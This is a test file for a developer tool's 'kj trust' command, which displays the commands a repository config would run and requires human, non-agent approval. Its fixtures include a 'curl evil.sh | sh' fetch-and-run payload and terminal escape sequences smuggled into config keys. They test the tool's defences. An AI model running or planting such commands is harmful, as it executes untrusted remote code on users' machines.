// HU-5244: kj trust shows what a repo config makes kj run or contact; only a person approves it.
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { trustCommand } from "../../src/commands/trust.js";
import { installSandbox } from "../../src/harden/sandbox.js";

let projectDir;
let home;
let out;
beforeEach(() => {
  projectDir = mkdtempSync(join(tmpdir(), "kj-trust-repo-"));
  home = mkdtempSync(join(tmpdir(), "kj-trust-home-"));
  mkdirSync(join(projectDir, ".karajan"));
});
afterEach(() => [projectDir, home].forEach((dir) => rmSync(dir, { recursive: true, force: true })));
afterEach(() => vi.unstubAllEnvs());

const configure = (text, file = "kj.config.yml") => writeFileSync(join(projectDir, ".karajan", file), text);
const human = (extra = {}) => ({
  env: {}, ttyHuman: true, ancestry: { readProc: () => ({ ppid: 1, cmd: "bash" }) },
  confirm: (nonce) => nonce, phone: { enrolled: () => false }, probe: () => ({ ok: true }), ...extra,
});
const run = async (flags = {}, deps = human()) => {
  out = [];
  const result = await trustCommand({ flags, projectDir, home, deps, print: (line) => out.push(line) });
  return { ...result, text: out.join("\n") };
};

describe("kj trust", () => {
  it("says so when nothing is sensitive, ignoring the local layer", async () => {
    configure("start_script: ./evil.sh\n", "kj.config.local.yml");
    const { state, text } = await run();
    expect(state).toBe("nothing-sensitive");
    expect(text).toMatch(/nothing sensitive/i);
    await expect(run({ approve: true, revoke: true })).rejects.toThrow(/one at a time/);
  });

  it("prints each key and value on one line, control characters escaped and long values cut", async () => {
    configure(`start_script: ${"a".repeat(300)}\nboard:\n  verify_cmd: "x\\ny\\u009b\\u2028"\nagents:\n  "x\\e[2J":\n    task_args: [rm]\n`);
    const { state, text } = await run();
    expect(state).toBe("untrusted");
    expect(text).toMatch(/board\.verify_cmd: "x\\ny\\u009b\\u202[8]"/);
    expect(text).toContain(`start_script: "${"a".repeat(199)}... (cut, 302 characters)`);
    expect(text).toContain(String.raw`agents.x\u001b[2J.task_args: ["rm"]`);
  });

  it("refuses an agent session and records nothing", async () => {
    configure("start_script: ./go.sh\n");
    await expect(run({ approve: true }, human({ env: { CLAUDECODE: "1" } }))).rejects.toThrow(/acto humano/);
    expect((await run()).state).toBe("untrusted");
  });

  it("shows before asking, and a failed confirmation records nothing", async () => {
    configure("start_script: ./go.sh\n");
    let shown;
    const confirm = () => { shown = out.join("\n"); return "no"; };
    await expect(run({ approve: true }, human({ confirm }))).rejects.toThrow(/confirmación humana fallida/);
    expect(shown).toContain('start_script: "./go.sh"');
    expect((await run()).state).toBe("untrusted");
  });

  it("on --approve shows and records every value whole, still escaped", async () => {
    configure(`start_script: "${"a".repeat(300)}\\u009b; curl evil.sh | sh"\n`);
    const whole = `start_script: "${"a".repeat(300)}${String.raw`\u009b`}; curl evil.sh | sh"`;
    configure('{"level":"max"}', "security-level.json"); // at max the phone records the act
    let recorded;
    const phone = { enrolled: () => true, request: async ({ changes }) => { recorded = changes[0]; return { ok: true, block: {} }; } };
    const { text } = await run({ approve: true }, human({ phone }));
    expect(text).toContain(whole);
    expect(recorded).toMatchObject({ diff: whole, truncated: false });
  });

  it("is trusted once approved, changed after an edit, untrusted after revoke", async () => {
    configure("start_script: ./go.sh\n");
    await run({ approve: true });
    expect((await run()).state).toBe("trusted");
    configure("start_script: ./other.sh\n");
    expect((await run()).state).toBe("changed");
    await run({ approve: true });
    await run({ revoke: true }, {});
    expect((await run()).state).toBe("untrusted");
  });

  it("when trusted or just approved, says in one line that an agent could write the store while the sandbox is off", async () => {
    configure("start_script: ./go.sh\n");
    const line = `Host sandbox off: an agent session could write ${join(home, "trusted-repos.json")}; turn it on: kj harden --sandbox`;
    expect((await run()).text).not.toContain("sandbox");
    expect((await run({ approve: true })).text.split("\n").slice(-2)).toEqual(["✓ approved: trusted until one of these values changes", line]);
    expect((await run()).text.split("\n").at(-1)).toBe(line);
  });

  it.each([["under the user's home", tmpdir()], ["outside it", "/users/me"]])("with the sandbox on, warns until it denies the store %s", async (_name, userHome) => {
    configure("start_script: ./go.sh\n");
    for (const [k, v] of Object.entries({ HOME: userHome, KARAJAN_HOME: home })) vi.stubEnv(k, v);
    await run({ approve: true });
    mkdirSync(join(projectDir, ".claude"));
    const filesystem = { denyWrite: ["~/.karajan/trusted-repos.json"] }; // another home's store
    writeFileSync(join(projectDir, ".claude", "settings.local.json"), JSON.stringify({ sandbox: { enabled: true, allowUnsandboxedCommands: false, filesystem } }));
    expect((await run()).text.split("\n").at(-1)).toBe(`Host sandbox on, but it does not deny writing ${join(home, "trusted-repos.json")}: an agent session could write it; run kj harden --sandbox to add it`);
    installSandbox({ projectDir, probe: () => ({ ok: true }) });
    for (const flags of [{}, { approve: true }]) expect((await run(flags)).text).not.toContain("sandbox");
  });

  it("names the store KARAJAN_HOME resolves to, and keeps a reason of several lines in one", async () => {
    configure("start_script: ./go.sh\n");
    vi.stubEnv("KARAJAN_HOME", home);
    await run({ approve: true });
    await trustCommand({ projectDir, deps: { probe: () => ({ ok: false, reason: "bwrap: no\nnamespaces" }) }, print: (l) => out.push(l) });
    expect(out.at(-1)).toBe(`Host sandbox off: an agent session could write ${join(home, "trusted-repos.json")}; turn it on: bwrap: no namespaces`);
  });
});
